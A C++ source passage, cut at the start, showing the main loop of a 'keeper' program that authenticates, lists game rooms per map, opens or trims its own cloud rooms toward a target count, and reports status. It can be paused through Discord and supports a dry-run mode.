        if (runSeconds > 0 && (tickStart - startTs >= (double)runSeconds)) {
            std::printf("%s [keeper] Reached MW_RUN_SECONDS=%d limit, exiting cleanly for workflow chaining.\n",
                        timeStr().c_str(), runSeconds);
            break;
        }

        AuthToken auth = ensureAuth(false);
        if (auth.s2.empty()) {
            std::printf("%s [keeper] Auth unavailable, retrying in 10s...\n", timeStr().c_str());
            std::fflush(stdout);
            if (runOnce) break;
            sleepMs(10000);
            continue;
        }

        int curTarget = gHoldTarget.load();
        std::string curPreset;
        { std::lock_guard<std::mutex> lk(gHoldMtx); curPreset = gHoldPreset; }
        auto curMapList = resolvePresetMaps(curPreset);

        if (!gHoldEnabled.load()) {
            if (now - lastHeartbeat >= 60.0) {
                lastHeartbeat = now;
                std::printf("%s [keeper] paused via Discord (?treocloud to resume)\n", timeStr().c_str());
                std::fflush(stdout);
            }
            if (runOnce) break;
            sleepMs((int)(CONFIG::SYNC_INTERVAL_SEC * 1000.0));
            continue;
        }

        std::vector<std::future<std::pair<std::string, std::vector<json>>>> listFuts;
        for (const auto& [wid, _mname] : curMapList) {
            listFuts.push_back(std::async(std::launch::async, [wid]() {
                return std::make_pair(wid, listMapRooms(wid));
            }));
        }
        std::map<std::string, std::vector<json>> liveByMap;
        for (auto& f : listFuts) {
            auto [wid, rms] = f.get();
            liveByMap[wid] = std::move(rms);
        }

        for (auto it = pending.begin(); it != pending.end(); ) {
            if (now - it->second.second > CONFIG::PENDING_MAX_TTL_SEC) it = pending.erase(it);
            else ++it;
        }

        std::vector<std::pair<std::string, std::string>> createJobs;
        std::vector<std::pair<std::string, std::string>> trimJobs;
        json mapsSnap = json::object();
        std::string summaryLine;

        std::string holdUinStr = std::to_string(auth.uin);
        std::string mainUinStr;
        { std::lock_guard<std::mutex> lk(gAuthMtx); mainUinStr = gMainUinStr; }

        for (const auto& [wid, mname] : curMapList) {
            const auto& rooms = liveByMap[wid];
            std::set<std::string> myLiveIds;
            std::vector<std::string> emptyOwnRids;
            for (const auto& rm : rooms) {
                std::string ou = jstr(rm, "owner_uin");
                std::string rid = jstr(rm, "room_id");
                if (ou == holdUinStr || ou == mainUinStr || pending.count(rid)) {
                    myLiveIds.insert(rid);
                    bool emptyRoom = (!rm.contains("uin_list") || !rm["uin_list"].is_array() || rm["uin_list"].empty());
                    if (emptyRoom && ou == holdUinStr) emptyOwnRids.push_back(rid);
                }
            }
            int recentPending = 0;
            for (const auto& [prid, pmeta] : pending) {
                if (pmeta.first == wid && !myLiveIds.count(prid) && (now - pmeta.second <= CONFIG::PENDING_COUNT_TTL_SEC)) {
                    ++recentPending;
                }
            }
            int buf = std::min(CONFIG::TARGET_BUFFER, std::max(1, curTarget / 8));
            int ensureTarget = curTarget + buf;
            int effective = (int)myLiveIds.size() + recentPending;
            int createN = std::min(std::max(0, ensureTarget - effective), CONFIG::MAX_ENSURE_PER_MAP);
            for (int i = 0; i < createN && (int)createJobs.size() < CONFIG::MAX_CREATES_PER_TICK; ++i) {
                createJobs.push_back({wid, mname});
            }
            if ((int)myLiveIds.size() > ensureTarget + 1 && !emptyOwnRids.empty()) {
                int excess = std::min((int)myLiveIds.size() - curTarget, (int)emptyOwnRids.size());
                for (int i = 0; i < excess && (int)trimJobs.size() < 24; ++i) {
                    trimJobs.push_back({emptyOwnRids[emptyOwnRids.size() - 1 - (size_t)i], wid});
                }
            }
            mapsSnap[wid] = {{"map_name", mname}, {"live_total", rooms.size()}, {"mine", myLiveIds.size()}, {"creating", createN}, {"target", curTarget}};
            if (!summaryLine.empty()) summaryLine += " | ";
            summaryLine += wid.substr(0, 6) + ":" + std::to_string(myLiveIds.size()) + "/" + std::to_string(curTarget);
        }

        int openedNow = 0;
        int trimmedNow = 0;
        if (!dryRun && !trimJobs.empty()) {
            std::vector<std::pair<std::string, std::future<json>>> tfuts;
            for (const auto& [rid, wid] : trimJobs) {
                tfuts.push_back({rid, std::async(std::launch::async, [rid, wid]() {
                    return closeCloudRoom(rid, wid);
                })});
            }
            for (auto& [rid, fut] : tfuts) {
                json tr = fut.get();
                if (tr.value("ok", false) || tr.value("already_closed", false)) {
                    pending.erase(rid);
                    ++trimmedNow;
                }
            }
        }
        if (dryRun) {
            openedNow = (int)createJobs.size();
            std::printf("%s [keeper] DRY RUN would create %d, trim %zu room(s) | %s\n", timeStr().c_str(), openedNow, trimJobs.size(), summaryLine.c_str());
        } else if (!createJobs.empty() || trimmedNow > 0) {
            std::vector<std::pair<std::string, std::future<json>>> cfuts;
            for (const auto& [wid, _mname] : createJobs) {
                cfuts.push_back({wid, std::async(std::launch::async, [wid, maxPlayer, password]() {
                    return createCloudRoom(wid, maxPlayer, password);
                })});
            }
            for (auto& [wid, fut] : cfuts) {
                json cr = fut.get();
                if (cr.value("ok", false)) {
                    std::string rid = jstr(cr, "room_id");
                    pending[rid] = {wid, nowSec()};
                    {
                        std::lock_guard<std::mutex> lk(gHoldMtx);
                        gRuntimeSpawnedIds.insert(rid);
                        if (gRuntimeSpawnedIds.size() > 2000) gRuntimeSpawnedIds.erase(gRuntimeSpawnedIds.begin());
                    }
                    ++openedNow;
                    ++totalSpawned;
                }
            }
            std::printf("%s [keeper] sync +%d opened -%d trimmed | %s\n", timeStr().c_str(), openedNow, trimmedNow, summaryLine.c_str());
            std::fflush(stdout);
        } else if (now - lastHeartbeat >= 60.0) {
            lastHeartbeat = now;
            std::printf("%s [keeper] steady | %s\n", timeStr().c_str(), summaryLine.c_str());
            std::fflush(stdout);
        }

        {
            std::lock_guard<std::mutex> lk(gStatusMtx);
            gLatestStatus = {
                {"state", "holding"},
                {"updated", timeStr()},
                {"uptime_sec", (int64_t)(now - startTs)},
                {"active_uin", auth.uin},
                {"total_spawned", totalSpawned},
                {"maps", mapsSnap}
            };
        }

        if (runOnce) break;
        sleepMs((int)(CONFIG::SYNC_INTERVAL_SEC * 1000.0));
        now = nowSec();
    }

    stopFlag.store(true);
    if (watchThread.joinable()) watchThread.join();
    if (discordThread.joinable()) discordThread.join();
    if (httpThread.joinable()) httpThread.join();
    cpCloseUnlocked();
#ifndef _WIN32
    curl_global_cleanup();
#endif
    return 0;
}
